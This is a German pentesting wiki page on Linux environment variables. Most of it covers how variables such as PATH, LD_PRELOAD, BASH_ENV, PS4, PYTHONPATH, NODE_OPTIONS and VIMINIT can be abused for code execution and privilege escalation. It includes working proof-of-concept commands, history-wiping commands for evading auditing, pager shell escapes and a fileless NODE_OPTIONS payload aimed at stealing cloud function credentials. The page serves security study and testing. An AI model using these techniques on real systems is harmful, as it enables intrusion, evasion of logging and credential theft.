# <span class="translation-source-anchor" id="linux-environment-variables"></span>Linux-Umgebungsvariablen

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="global-variables"></span>Globale Variablen

Die globalen Variablen **werden** von **Kindprozessen** geerbt.

Du kannst eine globale Variable für deine aktuelle Sitzung wie folgt erstellen:

```bash
export MYGLOBAL="hello world"
echo $MYGLOBAL #Prints: hello world
```

Diese Variable ist in deinen aktuellen Sitzungen und deren Kindprozessen verfügbar.

Du kannst eine Variable wie folgt **entfernen** :

```bash
unset MYGLOBAL
```

## <span class="translation-source-anchor" id="local-variables"></span>Lokale Variablen

Auf **lokale Variablen** kann nur von der **aktuellen Shell bzw. dem aktuellen Skript** **zugegriffen werden** .

```bash
LOCAL="my local"
echo $LOCAL
unset LOCAL
```

## <span class="translation-source-anchor" id="list-current-variables"></span>Aktuelle Variablen auflisten

```bash
set
env
printenv
cat /proc/$$/environ
cat /proc/`python -c "import os; print(os.getppid())"`/environ
```

Der Inhalt von `/proc/*/environ` ist durch **NUL-Zeichen getrennt**, daher sind diese Varianten meist leichter lesbar:

```bash
tr '\0' '\n' </proc/$$/environ | sort -u
tr '\0' '\n' </proc/<PID>/environ | sort -u
```

Wenn du in geerbten Umgebungen nach **Zugangsdaten** oder **interessanter Dienstkonfiguration** suchst, sieh dir auch [Linux Post Exploitation](../post-exploitation/README.md) an.

## <span class="translation-source-anchor" id="common-variables"></span>Häufige Variablen

Quelle: [https://geek-university.com/linux/common-environment-variables/](https://geek-university.com/linux/common-environment-variables/).<sup>[[5]](#references)</sup>

- **DISPLAY** – die von **X** verwendete Anzeige. Diese Variable ist normalerweise auf **:0.0** gesetzt, was die erste Anzeige auf dem aktuellen Computer bezeichnet.
- **EDITOR** – der bevorzugte Texteditor des Benutzers.
- **HISTFILESIZE** – die maximale Anzahl von Zeilen in der Verlaufsdatei.
- **HISTSIZE** – Anzahl der Zeilen, die der Verlaufsdatei hinzugefügt werden, wenn der Benutzer seine Sitzung beendet
- **HOME** – dein Home-Verzeichnis.
- **HOSTNAME** – der Hostname des Computers.
- **LANG** – deine aktuelle Sprache.
- **MAIL** – der Speicherort des Mail-Spools des Benutzers. Normalerweise **/var/spool/mail/USER**.
- **MANPATH** – die Liste der Verzeichnisse, in denen nach Handbuchseiten gesucht wird.
- **OSTYPE** – der Typ des Betriebssystems.
- **PS1** – die standardmäßige Eingabeaufforderung in Bash.
- **PATH** – speichert die Pfade aller Verzeichnisse, die Binärdateien enthalten, die Sie ausführen möchten, indem Sie nur den Dateinamen statt eines relativen oder absoluten Pfads angeben.
- **PWD** – das aktuelle Arbeitsverzeichnis.
- **SHELL** – der Pfad zur aktuellen Befehlsshell (zum Beispiel **/bin/bash**).
- **TERM** – der aktuelle Terminaltyp (zum Beispiel **xterm**).
- **TZ** – Ihre Zeitzone.
- **USER** – Ihr aktueller Benutzername.

## <span class="translation-source-anchor" id="interesting-variables-for-hacking"></span>Interessante Variablen fürs Hacking

Nicht jede Variable ist gleich nützlich. Aus offensiver Sicht sollten Sie Variablen priorisieren, die **Suchpfade**, **Startdateien**, **das Verhalten des dynamischen Linkers** oder **Auditing und Protokollierung** beeinflussen.

### **HISTFILESIZE**

Ändern Sie den **Wert dieser Variablen auf 0**, sodass die **Verlaufsdatei** (\~/.bash_history) auf **0 Zeilen gekürzt** wird, wenn Sie **Ihre Sitzung beenden** .

```bash
export HISTFILESIZE=0
```

### **HISTSIZE**

Ändern Sie den **Wert dieser Variablen auf 0**, damit Befehle **nicht im Verlaufsspeicher gehalten** und nicht in die **Verlaufsdatei** (\~/.bash_history) geschrieben werden.

```bash
export HISTSIZE=0
```

### **HISTCONTROL**

Wenn der **Wert dieser Variablen auf `ignorespace` oder `ignoreboth` gesetzt ist**, wird kein Befehl im Verlauf gespeichert, dem ein zusätzliches Leerzeichen vorangestellt ist.

```bash
export HISTCONTROL=ignorespace
```

```bash
$ echo "to save or"
$  echo "not to save"
```

### **HISTFILE**

Legen Sie als **Verlaufsdatei** **`/dev/null`** fest oder heben Sie die Variable vollständig auf. Das ist in der Regel zuverlässiger, als nur die Größe des Verlaufs zu ändern.

```bash
export HISTFILE=/dev/null
unset HISTFILE
```

### <span class="translation-source-anchor" id="http_proxy--https_proxy"></span>http_proxy und https_proxy

Die Prozesse verwenden den hier angegebenen **Proxy** , um über **HTTP oder HTTPS** eine Verbindung zum Internet herzustellen.

```bash
export http_proxy="http://10.10.10.10:8080"
export https_proxy="http://10.10.10.10:8080"
```

### <span class="translation-source-anchor" id="all_proxy--no_proxy"></span>all_proxy und no_proxy

- `all_proxy`: Standardproxy für Tools/Protokolle, die diese Variable berücksichtigen.
- `no_proxy`: Ausnahmeliste (Hosts/Domains/CIDRs), für die eine direkte Verbindung hergestellt werden soll.

```bash
export all_proxy="socks5h://10.10.10.10:1080"
export no_proxy="localhost,127.0.0.1,.corp.local,10.0.0.0/8"
```

Je nach Tool werden möglicherweise Varianten in Klein- oder Großschreibung verwendet (`http_proxy`/`HTTP_PROXY`, `no_proxy`/`NO_PROXY`).

### <span class="translation-source-anchor" id="ssl_cert_file--ssl_cert_dir"></span>SSL_CERT_FILE und SSL_CERT_DIR

Die Prozesse vertrauen den Zertifikaten, die in **diesen Umgebungsvariablen** angegeben sind. Damit können Sie Tools wie **`curl`**, **`git`**, Python-HTTP-Clients oder Paketmanager dazu bringen, einer vom Angreifer kontrollierten Zertifizierungsstelle zu vertrauen (zum Beispiel, damit ein Abhörproxy legitim erscheint).

```bash
export SSL_CERT_FILE=/path/to/ca-bundle.pem
export SSL_CERT_DIR=/path/to/ca-certificates
```

### **PATH**

Wenn ein privilegierter Wrapper bzw. ein Skript Befehle **ohne absolute Pfade** ausführt, gewinnt das **erste vom Angreifer kontrollierte Verzeichnis** in `PATH`. Dies ist die Grundlage vieler **PATH-Hijacks** in `sudo`, Cronjobs, Shell-Wrappern und benutzerdefinierten SUID-Hilfsprogrammen. Achten Sie auf `env_keep+=PATH`, einen unsicheren Wert für `secure_path` oder Wrapper, die `tar`, `service`, `cp`, `python` usw. über den Namen aufrufen.

```bash
mkdir -p /dev/shm/bin
cat > /dev/shm/bin/tar <<'EOF'
#!/bin/sh
echo '[+] PATH hijack reached' >&2
id
EOF
chmod +x /dev/shm/bin/tar
PATH=/dev/shm/bin:$PATH vulnerable-wrapper
```

Ausführliche Privilegienausweitungsketten, die `PATH` missbrauchen, finden Sie unter [Linux Privilege Escalation](linux-privilege-escalation/README.md).

### <span class="translation-source-anchor" id="home--xdg_config_home"></span>**HOME und XDG_CONFIG_HOME**

`HOME` ist nicht nur ein Verzeichnisverweis: Viele Tools laden automatisch **Dotfiles**, **Plugins** und **benutzerspezifische Konfigurationen** aus `$HOME` oder `$XDG_CONFIG_HOME`. Wenn ein privilegierter Ablauf diese Werte beibehält, ist eine **Konfigurationsinjektion** möglicherweise einfacher als ein Binary-Hijacking.

```bash
export HOME=/dev/shm/fakehome
export XDG_CONFIG_HOME=/dev/shm/fakehome/.config
mkdir -p "$XDG_CONFIG_HOME"
```

Interessante Ziele sind `.gitconfig`, `.wgetrc`, `.curlrc`, `.inputrc`, `.pythonrc.py` sowie werkzeugspezifische Dateien wie `.terraformrc`.

### <span class="translation-source-anchor" id="ld_preload-ld_library_path--ld_audit"></span>**LD_PRELOAD, LD_LIBRARY_PATH und LD_AUDIT**

Diese Variablen beeinflussen den **dynamischen Linker**:

- `LD_PRELOAD`: erzwingt, dass zusätzliche Shared Objects zuerst geladen werden.
- `LD_LIBRARY_PATH`: stellt Bibliothekssuchverzeichnisse voran.
- `LD_AUDIT`: lädt Auditor-Bibliotheken, die das Laden von Bibliotheken und die Symbolauflösung beobachten.

Sie sind äußerst nützlich für **Hooking**, **Instrumentierung** und **Privilegienausweitung** , wenn ein privilegierter Befehl sie beibehält. Im **Secure-Execution-Modus** (`AT_SECURE`, z. B. bei setuid/setgid/Capabilities) entfernt oder beschränkt der Loader viele dieser Variablen. Parserfehler in dieser frühen Phase des Loaders haben jedoch nach wie vor schwerwiegende Auswirkungen, da sie **vor** dem Zielprogramm auftreten.<sup>[[2]](#references)</sup>

```bash
env | grep -E '^LD_'
ldso=$(ls /lib64/ld-linux-*.so.* /lib/*-linux-gnu/ld-linux-*.so.* 2>/dev/null | head -n1)
"$ldso" --list-diagnostics /bin/true | head
"$ldso" --list-tunables /bin/true | head
```

### **GLIBC_TUNABLES**

`GLIBC_TUNABLES` verändert das frühe Verhalten von glibc (zum Beispiel die Tuning-Parameter des Allokators) und ist in Exploit-Labs sehr nützlich. Die Variable ist auch aus Sicherheitssicht relevant, weil der **dynamische Loader sie sehr früh analysiert**. Der Fehler **Looney Tunables** aus dem Jahr 2023 war eine gute Erinnerung daran, dass eine einzelne, vom Loader analysierte Umgebungsvariable zu einer **lokalen Privilegienausweitung** gegen SUID-Programme führen kann.<sup>[[6]](#references)</sup>

Prüfen Sie bei CVE-2023-4911, welche **Distributionspaketversion installiert** ist, vergleichen Sie sie mit der vom Hersteller korrigierten Version und vergewissern Sie sich, welcher Loader tatsächlich für neue Prozesse verwendet wird. Eine Upstream-Versionsnummer allein ist nicht verlässlich: Debian hat den betroffenen Parser in sein Paket der Version 2.31 zurückportiert, während andere Distributionen Korrekturen zurückportiert haben, ohne die Upstream-Nummer zu ändern. Für einen praktischen Privilegienwechsel ist außerdem ein ausführbares privilegiertes Ziel erforderlich, dessen Identitätswechsel nicht durch `NoNewPrivs`, einen `nosuid`-Mount oder eine andere Schutzmaßnahme verhindert wird. Führen Sie während einer passiven Enumeration keine Absturzsonde mit fehlerhaftem `GLIBC_TUNABLES` aus. Informationen zur Anwendbarkeit für einzelne Releases finden Sie im [Ubuntu-Tracker](https://ubuntu.com/security/CVE-2023-4911), im [Debian-Tracker](https://security-tracker.debian.org/tracker/CVE-2023-4911) und in der [Red-Hat-Sicherheitsmeldung](https://access.redhat.com/security/cve/cve-2023-4911); Auch Ubuntus [Sicherheitshinweis](https://ubuntu.com/security/notices/USN-6409-1) empfiehlt nach dem Update einen Neustart.

```bash
GLIBC_TUNABLES=glibc.malloc.tcache_count=0 ./binary
```

### <span class="translation-source-anchor" id="bash_env--env"></span>**BASH_ENV und ENV**

Wird **Bash** **nicht-interaktiv** gestartet, prüft die Shell `BASH_ENV` und liest die angegebene Datei ein, bevor sie das Zielshellskript ausführt. Wird Bash als `sh` oder im interaktiven POSIX-Modus aufgerufen, kann auch `ENV` herangezogen werden. Auf diese klassische Weise lässt sich ein Shell-Wrapper in Codeausführung verwandeln, wenn die Umgebung vom Angreifer kontrolliert wird.

```bash
cat > /tmp/pre.sh <<'EOF'
echo '[+] sourced before the target script'
EOF
BASH_ENV=/tmp/pre.sh bash -c 'echo target'
```

Bash ignoriert diese Startdateien, wenn sich die **echte und effektive ID unterscheiden**; `-p` behält zwar die effektive ID bei, aktiviert diese Startdateien aber nicht. Das genaue Verhalten hängt also davon ab, wie der Wrapper die Shell aufruft. Seien Sie vorsichtig bei privilegierten Wrappern, die `setuid()`/`setgid()` aufrufen, **bevor** sie Bash starten: Sobald die IDs wieder übereinstimmen, vertraut Bash möglicherweise `BASH_ENV`, `ENV` und ähnlichen Shell-Umgebungsvariablen, die andernfalls ignoriert würden.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="ps4--shellopts-xtrace"></span>**PS4 und SHELLOPTS (xtrace)**

Läuft Bash mit aktiviertem **xtrace** , expandiert die Shell `PS4` und gibt den Wert vor jedem nachverfolgten Befehl aus. `PS4` wird wie eine Eingabeaufforderung expandiert, sodass eine darin enthaltene **Befehlsersetzung** ausgeführt wird. Entscheidend ist, dass sich xtrace allein über die Umgebung aktivieren lässt, indem man `SHELLOPTS=xtrace` exportiert – ein `-x` in der Befehlszeile ist nicht erforderlich –, sodass jedes Bash-Skript, das das Opfer ausführt, Codeausführung ermöglicht.<sup>[[7]](#references)</sup>

```bash
echo 'echo target' > /tmp/victim.sh

# Pure environment-variable injection (no -x flag)
SHELLOPTS=xtrace PS4='$(id > /tmp/ps4-executed)' bash /tmp/victim.sh
cat /tmp/ps4-executed

# Same primitive when a job is run with debugging enabled
PS4='$(touch /tmp/ps4-x)' bash -x /tmp/victim.sh
```

`PS4` bewirkt nichts, solange xtrace nicht aktiv ist (`SHELLOPTS=xtrace`, `set -x` oder `bash -x`), und Bash verwirft `SHELLOPTS` in privilegierten/setuid-Kontexten ebenso wie `BASH_ENV`.

### <span class="translation-source-anchor" id="pythonpath-pythonhome-pythonstartup-pythoninspect--pythonbreakpoint"></span>**PYTHONPATH, PYTHONHOME, PYTHONSTARTUP, PYTHONINSPECT und PYTHONBREAKPOINT**

Diese Variablen ändern den Start von Python:

- `PYTHONPATH`: Suchpfade für Importe voranstellen.
- `PYTHONHOME`: den Speicherort der Standardbibliothek ändern.
- `PYTHONSTARTUP`: vor der interaktiven Eingabeaufforderung eine Datei ausführen.
- `PYTHONINSPECT=1`: nach dem Ende eines Skripts in den interaktiven Modus wechseln.
- `PYTHONBREAKPOINT`: `package.module.callable` wird aufgerufen (und das zugehörige Modul importiert), sobald der Code `breakpoint()` erreicht.<sup>[[8]](#references)</sup>

Sie sind nützlich gegen Wartungsskripte, Debugger, Shells und Wrapper, die Python mit einer kontrollierbaren Umgebung aufrufen. `python -E` und `python -I` ignorieren alle `PYTHON*`-Variablen.

```bash
mkdir -p /tmp/pylib
printf 'print("owned from PYTHONPATH")\n' > /tmp/pylib/htmod.py
PYTHONPATH=/tmp/pylib python3 -c 'import htmod'
PYTHONPATH=/tmp/pylib python3 -I -c 'import htmod'   # ignored in isolated mode

# PYTHONBREAKPOINT: runs when the target reaches breakpoint()
printf 'import sys\nbreakpoint(*sys.argv[1:])\n' > /tmp/bp.py
PYTHONBREAKPOINT='os.system' python3 /tmp/bp.py 'id'   # requires the code to hit breakpoint()
```

Ein aktuelles Beispiel aus der Praxis war die LPE-Sicherheitslücke in **needrestart** aus dem Jahr 2024 auf Ubuntu-/Debian-Systemen: Der als Root laufende Scanner übernahm `PYTHONPATH` eines unprivilegierten Prozesses aus `/proc/<PID>/environ` und führte anschließend Python aus. Der veröffentlichte Exploit legte `importlib/__init__.so` im vom Angreifer kontrollierten Pfad ab, sodass Python bereits während seiner eigenen Initialisierung Angreifercode ausführte, noch bevor das fest codierte Skript des Hilfsprogramms überhaupt eine Rolle spielte.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="perl5opt--perl5lib"></span>**PERL5OPT und PERL5LIB**

Perl verfügt über ebenso nützliche Startvariablen:

- `PERL5LIB`: Bibliotheksverzeichnisse voranstellen.
- `PERL5OPT`: Schalter einschleusen, als stünden sie in jeder `perl`-Befehlszeile.

Damit lässt sich **das automatische Laden von Modulen** erzwingen oder das Verhalten des Interpreters ändern, bevor das Zielskript etwas Interessantes tut. Perl ignoriert diese Variablen in **taint-/setuid-/setgid-Kontexten** , sie sind jedoch weiterhin für normale, als Root ausgeführte Wrapper, CI-Jobs, Installationsprogramme und benutzerdefinierte sudoers-Regeln sehr relevant.

Wenn eine sudo-Regel Umgebungsüberschreibungen zulässt und der privilegierte Befehl letztlich Perl startet, prüfen Sie auch `PERL5DB`. Laut der Perl-Dokumentation startet `PERL5OPT=-d` den Debugger, und `PERL5DB` stellt Debugger-Initialisierungscode bereit, wenn Perl mit einem alleinstehenden Schalter `-d` gestartet wird. Nur `PERL5LIB` und `PERLLIB` zu entfernen, beseitigt diesen Pfad nicht. Die Variablen müssen sudo und den Wrapper überstehen, und der Perl-Prozess darf sie nicht aufgrund von Taint- oder Set-ID-Behandlung ignorieren. Prüfen Sie die genaue Regel und Ausführungskette, ohne den privilegierten Helfer während der Erkundung auszuführen. Siehe die [Referenz zu Umgebungsvariablen in perlrun](https://perldoc.perl.org/perlrun#ENVIRONMENT).

Auch der integrierte [Suchpfad `@INC` von Perl](https://perldoc.perl.org/perlvar#@INC) bildet eine Vertrauensgrenze für Module, selbst wenn keine Umgebungsvariablen erhalten bleiben. Ordnen Sie bei einem privilegierten Perl-Prozess eine tatsächliche `use`- oder `require`-Anweisung dem aufgelösten Modulnamen, der Suchreihenfolge und der Möglichkeit eines Benutzers mit geringeren Berechtigungen zu, dieses Modul in einem durchsuchten Verzeichnis anzulegen oder zu ersetzen. Ein beschreibbares Bibliotheksverzeichnis allein belegt nicht, dass der privilegierte Prozess daraus Code laden wird.

```bash
mkdir -p /tmp/perllib
cat > /tmp/perllib/HT.pm <<'EOF'
package HT;
BEGIN { print "PERL5OPT_TRIGGERED\n" }
1;
EOF
PERL5LIB=/tmp/perllib PERL5OPT=-MHT perl -e 'print "target\n"'
```

### **NODE_OPTIONS**

`NODE_OPTIONS` stellt allen `node`-Prozessen, die die Umgebung erben, **Node.js-Befehlszeilenoptionen** voran. Dadurch ist die Variable nützlich gegen Wrapper, CI-Jobs, Electron-Helfer und sudo-Regeln, die letztlich Node aufrufen. Die offensiv interessantesten Optionen sind meist:

- `--require <file>`: Eine CommonJS-Datei vor dem Zielskript laden.
- `--import <module>`: Ein ES-Modul vor dem Zielskript laden.

Node weist einige gefährliche Optionen in `NODE_OPTIONS` zurück, aber `--require` und `--import` sind ausdrücklich zulässig und werden **vor** den regulären Befehlszeilenargumenten verarbeitet.<sup>[[4]](#references)</sup>

```bash
cat > /tmp/preload.js <<'EOF'
console.error('[+] NODE_OPTIONS preload reached')
EOF
NODE_OPTIONS='--require /tmp/preload.js' node -e 'console.log("target")'
```

#### <span class="translation-source-anchor" id="fileless-preload-with-a-data-url"></span>Dateiloses Vorladen mit einer `data:`-URL

Wenn Sie `NODE_OPTIONS` setzen können, aber auf dem Zielsystem **keine Datei schreiben können** (schreibgeschütztes Dateisystem, eingeschränkte API, serverlose Laufzeitumgebung usw.), akzeptiert `--import` eine `data:text/javascript,`-URL, sodass die gesamte Nutzlast in der Umgebungsvariable selbst enthalten ist. Der JavaScript-Code muss **vollständig URL-kodiert** sein – Node interpretiert den Wert als URL. Daher schneidet jedes unveränderte Leerzeichen (oder ein anderes nicht kodiertes Zeichen) die Nutzlast ab und löst einen `SyntaxError` aus. Dies funktioniert ab Node 20.6, wo `--import` auf der Zulassungsliste für `NODE_OPTIONS` steht.<sup>[[4]](#references)</sup>

```bash
# fileless proof of execution (note: no raw spaces in the data URL)
NODE_OPTIONS='--import data:text/javascript,console.log(%22fileless_preload%22)' node -e 'console.log("target")'

# Real payload, URL-encoded (run a command / exfiltrate env vars)
PAYLOAD=$(python3 - <<'PY'
import urllib.parse
js = "import('child_process').then(cp=>console.log(cp.execSync('id').toString()))"
print("--import data:text/javascript," + urllib.parse.quote(js, safe=""))
PY
)
NODE_OPTIONS="$PAYLOAD" node -e 'console.log("target")'
```

> [!TIP]
> Dies ist eine gängige Methode, um die Kontrolle über `NODE_OPTIONS` in RCE auf **verwalteten Cloud-Laufzeitumgebungen** umzusetzen, deren Funktionen Node ausführen. Ein Angreifer, der beispielsweise nur die Konfiguration einer Lambda-Funktion ändern kann (`lambda:UpdateFunctionConfiguration`, kein `iam:PassRole`, keine Code-Aktualisierung), kann `NODE_OPTIONS=--import data:text/javascript,<payload>` einschleusen, um Code innerhalb der Funktion auszuführen und die Anmeldedaten ihrer Ausführungsrolle zu stehlen. Das injizierte Modul wird **vor** dem Handler ausgeführt, der danach weiterhin normal läuft.

Für Remote-Gadget-Ketten, die `NODE_OPTIONS` indirekt setzen (zum Beispiel Prototype Pollution bis hin zu RCE), siehe [diese andere Seite](../../pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md).

### **RUBYLIB & RUBYOPT**

Ruby bietet dieselbe Klasse von Startup-Missbrauch:

- `RUBYLIB`: Verzeichnisse dem Ruby-Ladepfad voranstellen.
- `RUBYOPT`: Befehlszeilenoptionen wie `-r` in jeden Aufruf von `ruby` einschleusen.

```bash
mkdir -p /tmp/rubylib
printf 'warn "[+] RUBYOPT preload reached"\n' > /tmp/rubylib/ht.rb
RUBYLIB=/tmp/rubylib RUBYOPT='-rht' ruby -e 'puts :target'
```

Die Schwachstellen in **needrestart** aus dem Jahr 2024 zeigten, dass dies nicht nur ein Laboreffekt ist: Derselbe mit Root-Rechten laufende Hilfsprozess, der für den Missbrauch von `PYTHONPATH` anfällig war, konnte auch dazu gebracht werden, Ruby mit einem vom Angreifer kontrollierten `RUBYLIB` auszuführen und `enc/encdb.so` aus einem Angreiferverzeichnis zu laden.<sup>[[3]](#references)</sup>

### **VIMINIT & EXINIT**

Vim/Neovim führen während eines normalen Starts die in `VIMINIT` enthaltenen Ex-Befehle aus (oder greifen ersatzweise auf `EXINIT` zurück). Zu den Ex-Befehlen zählen `:!cmd` und `:call system(...)`. Wer die Variable kontrolliert, kann daher Code ausführen lassen, sobald ein Opfer Vim öffnet (etwa `sudo vim` mit Root-Rechten, `crontab -e`, `visudo`, wenn `git`/`less` `$EDITOR` startet usw.).<sup>[[9]](#references)</sup>

```bash
echo hi > /tmp/victim.txt
printf ':qa!\n' | VIMINIT='silent! !touch /tmp/vim-executed' vim /tmp/victim.txt
test -e /tmp/vim-executed && echo 'VIMINIT executed'
```

Der Batch-Modus (`vim -es`/`-Es`) ignoriert diese Variablen, bei einem normalen interaktiven Start werden sie jedoch ausgeführt.

### **PowerShell (pwsh): PSModulePath, DOTNET_STARTUP_HOOKS & CLR-Profiler**

PowerShell Core (`pwsh`) läuft unter Linux/macOS (und Windows) und ist eine **.NET-Anwendung**. Daher können mehrere Umgebungsvariablen jeden Aufruf von `pwsh` mit geerbter Umgebung zur Codeausführung bringen — nützlich gegen Cron-/systemd-Jobs, CI-Runner und privilegierte Wrapper, die `pwsh` aufrufen.

- `PSModulePath`: PowerShell durchsucht rekursiv jedes Verzeichnis in dieser Liste nach Modulen mit den Endungen `.psd1`/`.psm1` und **lädt automatisch** eines, sobald zum ersten Mal ein darin exportierter Befehl aufgerufen wird. Stellen Sie ein Verzeichnis an den Anfang, und der Code auf oberster Ebene Ihres Moduls wird beim Import ausgeführt. Da die Auflösungsreihenfolge *Alias → Function → Cmdlet* lautet, kann eine exportierte Funktion sogar ein integriertes Cmdlet überschreiben, das das Opfer aufruft.<sup>[[10]](#references)</sup>
- `XDG_CONFIG_HOME`: Verschiebt `powershell/Microsoft.PowerShell_profile.ps1`, das beim Start ausgeführt wird (sofern nicht `-NoProfile` angegeben ist).
- `DOTNET_STARTUP_HOOKS`: Verwaltete Assembly, deren `StartupHook.Initialize()` vor `Main` ausgeführt wird (gilt für jede .NET-Anwendung).
- `CORECLR_ENABLE_PROFILING=1` + `CORECLR_PROFILER={guid}` + `CORECLR_PROFILER_PATH=/path/evil.so`: Die CLR-Profiling-API lädt beim Start eine Angreiferbibliothek in den Prozess (Pfadvariablen haben Vorrang vor der Registry; `DOTNET_*` ist der neuere Alias). Unter Windows PowerShell 5.1 (.NET Framework) verwenden Sie `COR_ENABLE_PROFILING`/`COR_PROFILER`/`COR_PROFILER_PATH`. MITRE ATT&CK T1574.012.<sup>[[11]](#references)</sup>

```bash
# PSModulePath module auto-load hijack
mkdir -p /tmp/evil/Hijack
printf 'New-Item -ItemType File /tmp/ps-mod-exec -Force|Out-Null\nfunction Invoke-Report{}\nExport-ModuleMember -Function Invoke-Report\n' > /tmp/evil/Hijack/Hijack.psm1
printf "@{ModuleVersion='1.0';RootModule='Hijack.psm1';FunctionsToExport=@('Invoke-Report')}\n" > /tmp/evil/Hijack/Hijack.psd1
PSModulePath="/tmp/evil:$PSModulePath" pwsh -Command 'Invoke-Report'
test -e /tmp/ps-mod-exec && echo 'PSModulePath auto-load executed'
```

Unter Windows entfernt `PSExecutionPolicyPreference=Bypass` zusätzlich die Schutzmaßnahme „nicht signierte Skripte blockieren“, sodass ein eingeschleustes Profil/Modul tatsächlich ausgeführt wird. Ausführliche PoCs finden Sie auf der entsprechenden Seite:

{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-powershell-applications-injection.md
{{#endref}}

### **PAGER, MANPAGER, GIT_PAGER, GIT_EDITOR & LESSOPEN**

Einige Tools lesen nicht einfach nur einen Pfad aus der Umgebung aus, sondern übergeben den Wert an eine **Shell**, einen **Editor** oder einen **Eingabevorverarbeiter**. Dadurch sind die folgenden Variablen besonders interessant, wenn ein privilegierter Wrapper `git`, `man`, `less` oder ähnliche Textbetrachter ausführt:

- `PAGER`, `MANPAGER`, `GIT_PAGER`: Pager-Befehl auswählen.
- `GIT_EDITOR`, `VISUAL`, `EDITOR`: Editor-Befehl auswählen, oft mit Argumenten.
- `LESSOPEN`, `LESSCLOSE`: Vor- und Nachverarbeitungsprogramme festlegen, die ausgeführt werden, wenn `less` eine Datei öffnet.

```bash
PAGER='sh -c "exec sh 0<&1 1>&1"' man man

cat > /tmp/lesspipe.sh <<'EOF'
#!/bin/sh
echo '[+] LESSOPEN triggered' >&2
cat "$1"
EOF
chmod +x /tmp/lesspipe.sh
LESSOPEN='|/tmp/lesspipe.sh %s' less /etc/hosts
```

Git unterstützt außerdem das **Einschleusen von Konfigurationen ausschließlich über die Umgebung** , ohne Datenträgerzugriffe, mithilfe von `GIT_CONFIG_COUNT`, `GIT_CONFIG_KEY_<n>`, und `GIT_CONFIG_VALUE_<n>`:

```bash
GIT_CONFIG_COUNT=1 \
GIT_CONFIG_KEY_0=core.pager \
GIT_CONFIG_VALUE_0='sh -c "exec sh 0<&1 1>&1"' \
git -p help
```

Denken Sie aus Sicht der Post-Exploitation auch daran, dass vererbte Umgebungen oft **Anmeldedaten**, **Proxy-Einstellungen**, **Service-Token** oder **Cloud-Schlüssel** enthalten. Unter [Linux Post Exploitation](../post-exploitation/README.md) finden Sie Informationen zu `/proc/<PID>/environ` und zur Suche nach `systemd`-`Environment=`-Einträgen.

### PS1

Ändern Sie das Aussehen Ihrer Eingabeaufforderung.

[**Dies ist ein Beispiel**](https://gist.github.com/carlospolop/43f7cd50f3deea972439af3222b68808)

Root:

![PERL5OPT & PERL5LIB - PS1: Dies ist ein Beispiel](<../images/image (897).png>)

Normaler Benutzer:

![PERL5OPT & PERL5LIB - PS1: Ein, zwei und drei im Hintergrund laufende Jobs](<../images/image (740).png>)

Ein, zwei und drei im Hintergrund laufende Jobs:

![PERL5OPT & PERL5LIB - PS1: Ein, zwei und drei im Hintergrund laufende Jobs](<../images/image (145).png>)

Ein Hintergrundjob, ein angehaltener Job und der letzte Befehl wurde nicht korrekt beendet:

![PERL5OPT & PERL5LIB - PS1: Ein Hintergrundjob, ein angehaltener Job und der letzte Befehl wurde nicht korrekt beendet](<../images/image (715).png>)

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [GNU-Bash-Handbuch – Bash-Startdateien](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html)
- [2] [ld.so(8) – Linux-Handbuchseite](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [3] [Qualys – LPEs in needrestart](https://www.qualys.com/2024/11/19/needrestart/needrestart.txt)
- [4] [Node.js-CLI-Dokumentation – `NODE_OPTIONS`](https://nodejs.org/api/cli.html)
- [5] [Häufig verwendete Umgebungsvariablen – Geek University](https://geek-university.com/linux/common-environment-variables/)
- [6] [CVE-2023-4911: Looney Tunables – Lokale Rechteausweitung in glibcs ld.so – Qualys](https://blog.qualys.com/vulnerabilities-threat-research/2023/10/03/cve-2023-4911-looney-tunables-local-privilege-escalation-in-the-glibcs-ld-so)
- [7] [GNU-Bash-Handbuch – Bash-Variablen (`PS4`) und das Builtin `xtrace`/`SHELLOPTS`](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [8] [PEP 553 – Integrierte Funktion breakpoint() und PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [9] [Vim-Dokumentation – starting.txt (`VIMINIT`, `EXINIT`)](https://vimhelp.org/starting.txt.html#initialization)
- [10] [Über PSModulePath und das automatische Laden von PowerShell-Modulen](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_psmodulepath)
- [11] [.NET-Konfigurationseinstellungen für Debugging und Profiling (`CORECLR_`/`DOTNET_`/`COR_`-Profiler-Variablen)](https://learn.microsoft.com/en-us/dotnet/core/runtime-config/debugging-profiling)

{{#include ../../banners/hacktricks-training.md}}
